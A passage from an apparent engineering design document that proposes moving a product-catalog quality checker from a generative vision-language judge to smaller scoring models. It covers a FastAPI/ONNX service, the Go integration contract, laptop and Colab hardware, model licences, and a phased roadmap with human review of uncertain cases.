  "score": 0.38,
  "thresholds": {"pass": 0.15, "fail": 0.80},
  "model": "siglip2-base-patch16-224@<revision>",
  "reason": "Image is closest to 'smartphone' (expected category) but similarity to the product name is low; likely a look-alike model."
}
```

- `confidence` is the calibrated probability of the chosen decision.
- `reason` is built from the features or evidence (the top category, the contradicting sentence pair, the matched code pattern). It is not generated text.

### Handling uncertain predictions

- **REVIEW goes to a human queue**, with the evidence attached.
- **Human decisions are stored** as new labelled data, and periodically used to re-calibrate and re-train.
- **Sensitive checks (legality) never auto-PASS** a product that matches a sensitive category, whatever the score.
- **A missing or failed model call gives "not run".** It is never PASS, the same as the current service's behaviour.

---

## 8. Proposed system architecture

The current design principle stays: **models produce facts and scores; the Rego rules make the decisions.** Thresholds and the legality policy are **data** given to the rules, so they can change without code changes.

```mermaid
flowchart TB
    subgraph Go["Go Catalog Quality Service (existing)"]
        H["POST /check handler"] --> EN["Enricher / orchestrator"]
        EN --> M["media: fetch, decode, blur<br/>(no ML)"]
        EN --> J["AI judge (Ollama / vLLM / Claude)<br/>kept as is"]
        EN --> DC["Decision-model client<br/>(new, HTTP)"]
        EN --> R["Rego rules<br/>+ thresholds & policy as data"]
        R --> OUT["Report: score, findings,<br/>PASS / FAIL / REVIEW"]
    end

    subgraph Py["Model Inference Service (new, Python)"]
        API["FastAPI<br/>/v1/image-text · /v1/text-classify · /v1/nli · /v1/embed"]
        API --> IM["SigLIP 2<br/>image–text"]
        API --> TC["Code / content classifier<br/>(char-n-gram LR → fine-tuned encoder)"]
        API --> NLI["mDeBERTa-v3 NLI"]
        API --> EMB["multilingual-e5 embeddings<br/>+ pHash"]
        API --> LG["Legality category tagger"]
    end

    DC -- "HTTP/JSON, batched, timeout" --> API
    R -. "REVIEW items" .-> Q["Human review queue"]
    Q -. "decisions = new labels" .-> DS[("Labelled dataset")]
    DS -. "retrain / recalibrate" .-> Py
```

### Which serving stack

| Option | Use it? | Reason |
|---|---|---|
| **Hugging Face Transformers** | **For development, evaluation and fine-tuning** | Reference implementation for every model listed; easiest to experiment with |
| **ONNX Runtime** (export with [Optimum](https://huggingface.co/docs/optimum/index)) | **For serving** | Usually faster CPU inference than eager PyTorch, a smaller runtime, optional int8 quantisation. Accuracy must be re-measured after export and quantisation. |
| **FastAPI** | **Yes, as the HTTP layer** | Simple, typed request and response models, OpenAPI docs, async |
| **vLLM** | **No** | Built for *generative* LLM serving (KV cache, token-by-token decoding). These models do one forward pass and return scores. vLLM can serve some pooling and embedding models, but it adds weight and offers no advantage here. |
| Hugging Face [Text Embeddings Inference](https://github.com/huggingface/text-embeddings-inference) | Optional, for embeddings only | A fast server for embedding and some classifier models. Check its licence and model support before adopting it. |

### One service or many

**Start with one Python service hosting all models.**
- **Memory:** together they need about 4–5 GB of RAM in fp32, or about half with int8.
- **Simplicity:** one deployment, one health check, one version to track.
- **Shared code:** shared image decoding and batching.

**Split a model into its own service only when there is a measured reason:**
- it needs a GPU while the others don't (for example, a fine-tuned SigLIP at high volume);
- its traffic or latency profile differs (bulk duplicate embedding of large catalogs);
- it must be released on its own schedule (the legality tagger, tied to policy versions).

---

## 9. Go-to-Python integration

The service already talks to Ollama and vLLM over HTTP/JSON with timeouts, readiness checks and "not judged" handling (`internal/judge`). The same pattern fits the model service. **Nothing below is implemented; it is the proposed contract.**

**Request** (one call per check type per batch of products):

```http
POST /v1/image-text/score
Content-Type: application/json
Authorization: Bearer <MODEL_API_KEY>
```
```json
{
  "items": [
    {"key": "item-samsung-shoe",
     "image_jpeg_b64": "/9j/4AAQ...",
     "name": "Samsung Galaxy A15 128GB",
     "category": "smartphone"}
  ]
}
```

**Response**

```json
{
  "model": "siglip2-base-patch16-224",
  "model_revision": "<hf commit>",
  "calibration_version": "2026-12-01",
  "results": [
    {"key": "item-samsung-shoe",
     "score": 0.91,
     "evidence": {"s_name": 0.03, "top_category": "shoe", "s_top": 0.71, "s_expected_category": 0.04}}
  ]
}
```

**Integration rules**

| Topic | Approach |
|---|---|
| Transport | HTTP/JSON (consistent with the existing providers). gRPC is possible later if payload size or latency demand it. |
| Batching | Go sends up to N items per call. The Python side runs one batched forward pass. |
| Images | Reuse the 448 px JPEG the media step already produces. Never send the original URL, so the model service does not fetch the internet. |
| Timeouts and cancellation | A per-request deadline from Go's `context`. When it expires, the check is reported as **not run**, never PASS. |
| Health | `GET /healthz` plus `GET /v1/models` (loaded models and versions), checked at startup like `vllm ready`. |
| Versioning | Every response names the model revision and calibration version. They are stored in the report for audit. |
| Decisions | Python returns **scores and evidence only**. Thresholds and policy live with the Rego rules as data, so one place decides. |
| Security | A bearer token, no public exposure, no catalog data written to logs |
| Alternative | Run ONNX models inside Go through cgo bindings to ONNX Runtime. This avoids a second service, but tokenisers and image pre-processing would have to be re-implemented in Go, which is a real accuracy risk. **Not recommended** for the first version. |

---

## 10. Hardware and deployment

### What runs where

| Model | Laptop CPU (Ubuntu 24.04, 12 threads, 15 GB RAM, no NVIDIA GPU) | Needs a GPU? |
|---|---|---|
| Char-n-gram classifier, pHash | Yes, well under 1 ms per item | No |
| MiniLM-L12 / e5-base embeddings | Yes (**estimate**: ~10–50 ms per text) | No; a GPU only for embedding very large catalogs |
| mDeBERTa NLI | Yes (**estimate**: ~20–80 ms per pair; filter pairs first) | No |
| SigLIP 2 base | Yes (**estimate**: ~0.1–0.5 s per image) | No for checks; helpful for bulk scoring |
| Fine-tuning SigLIP / mDeBERTa / XLM-R | Possible but slow | **Recommended**: Colab T4 is enough for base-size models |
| Qwen2.5-VL-3B (current, for comparison) | 19–46 s per product (**measured**) | Yes, for practical speed |

All CPU latencies above are estimates. **Phase 1 measures them** on this laptop, using ONNX Runtime fp32 and int8.

### Using Google Colab

- **For evaluation and fine-tuning:**
  1. Upload the dataset (or mount Google Drive).
  2. Run the training notebook on the T4.
  3. Download the fine-tuned weights or the ONNX export.
  4. Serve locally on CPU.

  This keeps Colab off the request path entirely.
- **For a temporary remote inference trial**, use the same pattern as `docs/VLLM_COLAB_SETUP.md`: FastAPI on Colab plus a Cloudflare Quick Tunnel.

### Is a Cloudflare Tunnel necessary?

- **No, for the recommended path.** These models run on the laptop CPU, so the Go service calls `http://localhost:<port>`.
- **Only if** a model is hosted on Colab during a trial, because Colab has no public address. The limitations in `docs/VLLM_COLAB_SETUP.md` (temporary URL, about 100 s request limit, no uptime guarantee) apply.

### Is vLLM necessary?

**No.** See section 8. vLLM remains relevant only for the existing generative judge.

### Resource needs (approximate)

| Setup | RAM | Disk | GPU |
|---|---|---|---|
| All recommended models, fp32, one service | ~4–5 GB | ~5 GB | None |
| Same, int8 ONNX | ~2–3 GB | ~2–3 GB | None |
| Fine-tuning a base model | — | — | Colab T4 (free tier, not guaranteed) |

The existing Ollama container needs about 4 GB when its model is loaded. Both fit on the laptop together, but not with much headroom while the browser and IDE are running.

---

## 11. Cost and licensing

### Cost

| Item | Cost |
|---|---|
| Inference on the laptop CPU | No cash cost |
| Fine-tuning on Colab Free | Free, but GPU access is not guaranteed and sessions end |
| Paid GPU, only if needed for training at scale | Billed per hour by the provider. Check current prices before committing. |
| Production inference for these models | A CPU server is typically enough. Compare with a GPU server for the current VLM path, which is a far larger running cost. |
| Human review | The real ongoing cost: the review rate × catalog volume × minutes per review. Thresholds trade this against error rates. |
| Labelling | The main one-off cost. Plan for hundreds of examples per class per check, more for legality. |

### Licensing

| Model | Licence | Commercial use |
|---|---|---|
| SigLIP / SigLIP 2 | Apache-2.0 | Yes |
| OpenAI CLIP | MIT code; card limits deployed use | **Avoid in production**; use OpenCLIP or SigLIP instead |
| OpenCLIP LAION weights | MIT | Yes (note that the LAION training data has its own considerations) |
| DeBERTa-v3, mDeBERTa-v3 | MIT | Yes |
| MoritzLaurer mDeBERTa NLI | MIT | Yes; confirm the training-data terms on the card |
| cross-encoder/nli-deberta-v3-base | Apache-2.0 | Yes |
| IndoBERT p1, XLM-R | MIT | Yes |
| CodeBERT | MIT (GitHub repo) | Yes; confirm on the card |
| MiniLM-L12 multilingual | Apache-2.0 | Yes |
| multilingual-e5, BGE-M3 | MIT | Yes |
| Qwen2.5-VL-3B | Qwen research licence | **Confirm before any commercial use** |

Also check the licences of **training data**: catalog listings, product images (for example Unsplash's licence), and security payload corpora. Fine-tuned weights may inherit their restrictions.

---

## 12. Recommendations and roadmap

### Recommendations

1. **Do not use ML where code is exact.** Keep checks 1 and 3 and exact duplicates as they are, and keep the blur rule until labelled data shows a problem.
2. **Check 4:** evaluate **SigLIP 2 base** zero-shot against Qwen on `eval/imagematch` (150 cases) and the image part of `eval/judge`. Route look-alike cases to REVIEW.
3. **Check 5:** add decoding plus a **char-n-gram classifier** next to the symbol rule. Compare it against Qwen on `eval/codecheck` (208 cases), after training on a **separate** dataset.
4. **Check 7:** keep the numeric rule and add **multilingual mDeBERTa-v3 NLI** for colours, materials and types.
5. **Check 8:** add **multilingual-e5** text embeddings plus **pHash** and SigLIP image similarity, and treat variants explicitly.
6. **Check 6:** build the **jurisdiction policy table with the compliance team first**. Use models only to tag candidate categories, and send restricted or uncertain cases to **human review**.
7. **Serving:** **one FastAPI + ONNX Runtime service on CPU**. Go sends HTTP/JSON; Python returns scores and evidence; Rego decides with thresholds as data. **No vLLM**, and no tunnel unless a trial runs on Colab.
8. **Keep the generative judge (Ollama / vLLM) available** during the transition, as a comparison and optionally as a second opinion on REVIEW cases. Do not remove it.

### Roadmap

```mermaid
gantt
    dateFormat  YYYY-MM-DD
    title Decision-model roadmap (durations are planning estimates)
    section Phase 0 – Benchmark
    Freeze eval sets, scoring script for all checks   :p0, 2026-12-01, 7d
    section Phase 1 – Zero-shot trial (CPU)
    SigLIP 2, NLI, embeddings vs Qwen on eval sets    :p1, after p0, 14d
    Measure CPU latency (ONNX fp32 / int8)            :after p0, 14d
    section Phase 2 – Data
    Labelling guides, collect & label data             :p2, after p1, 28d
    Legality policy table with compliance              :after p0, 42d
    section Phase 3 – Train & calibrate
    Char-n-gram classifier, fine-tune where needed     :p3, after p2, 21d
    Calibrate, choose thresholds on validation         :after p2, 21d
    section Phase 4 – Serve
    FastAPI + ONNX service, Go client, Rego thresholds :p4, after p3, 21d
    section Phase 5 – Shadow & rollout
    Shadow mode next to current judge, compare         :p5, after p4, 28d
    Gradual rollout per check                          :after p5, 14d
```

| Phase | Goal | Exit criterion (a decision gate) |
|---|---|---|
| 0. Benchmark | One scoring script for checks 4–8 on the existing `eval/` sets | Qwen baseline numbers reproduced |
| 1. Zero-shot trial | Run the pretrained models on the same sets, on the laptop CPU | For each check: is recall or precision at least equal to Qwen, at far lower latency? If not, that check needs fine-tuning or stays on the judge. |
| 2. Data | Labelled train / validation / test sets per check, and the policy table | Agreement κ ≥ 0.7; group-split; enough examples per class |
| 3. Train and calibrate | Fine-tune only where Phase 1 fell short; calibrate; pick `t_pass` and `t_fail` | Test-set targets met with confidence intervals; review rate acceptable |
| 4. Serve | Model service, Go client, thresholds as Rego data | Same results through the service as offline; latency within budget |
| 5. Shadow, then rollout | Run beside the current checks without affecting reports; compare on real traffic | Agreement and disagreement analysed; humans confirm the gains; roll out one check at a time |

**What success looks like:** for each of checks 4, 5, 7 and 8, a decision model that matches or beats the measured Qwen baseline on held-out data. It should be one to two orders of magnitude faster on CPU, have a calibrated REVIEW band, and give a recorded reason. For check 6: a documented, versioned legality policy, with models that raise candidates and people who decide.
